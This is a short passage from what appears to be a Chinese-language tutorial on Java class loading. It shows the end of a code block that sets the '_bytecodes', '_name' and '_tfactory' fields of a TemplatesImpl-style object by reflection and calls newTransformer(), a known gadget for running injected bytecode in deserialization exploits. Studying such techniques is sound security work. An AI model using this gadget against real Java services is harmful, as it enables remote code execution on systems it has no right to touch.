        setFieldValue(obj,"_bytecodes",new byte[][]{jc.getBytes()});
        setFieldValue(obj,"_name","");
        setFieldValue(obj,"_tfactory",new TransformerFactoryImpl());

        obj.newTransformer();
    }

    //通过反射设置私有属性
    private static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj,value);
    }

}

```

## JSP CLassLoader
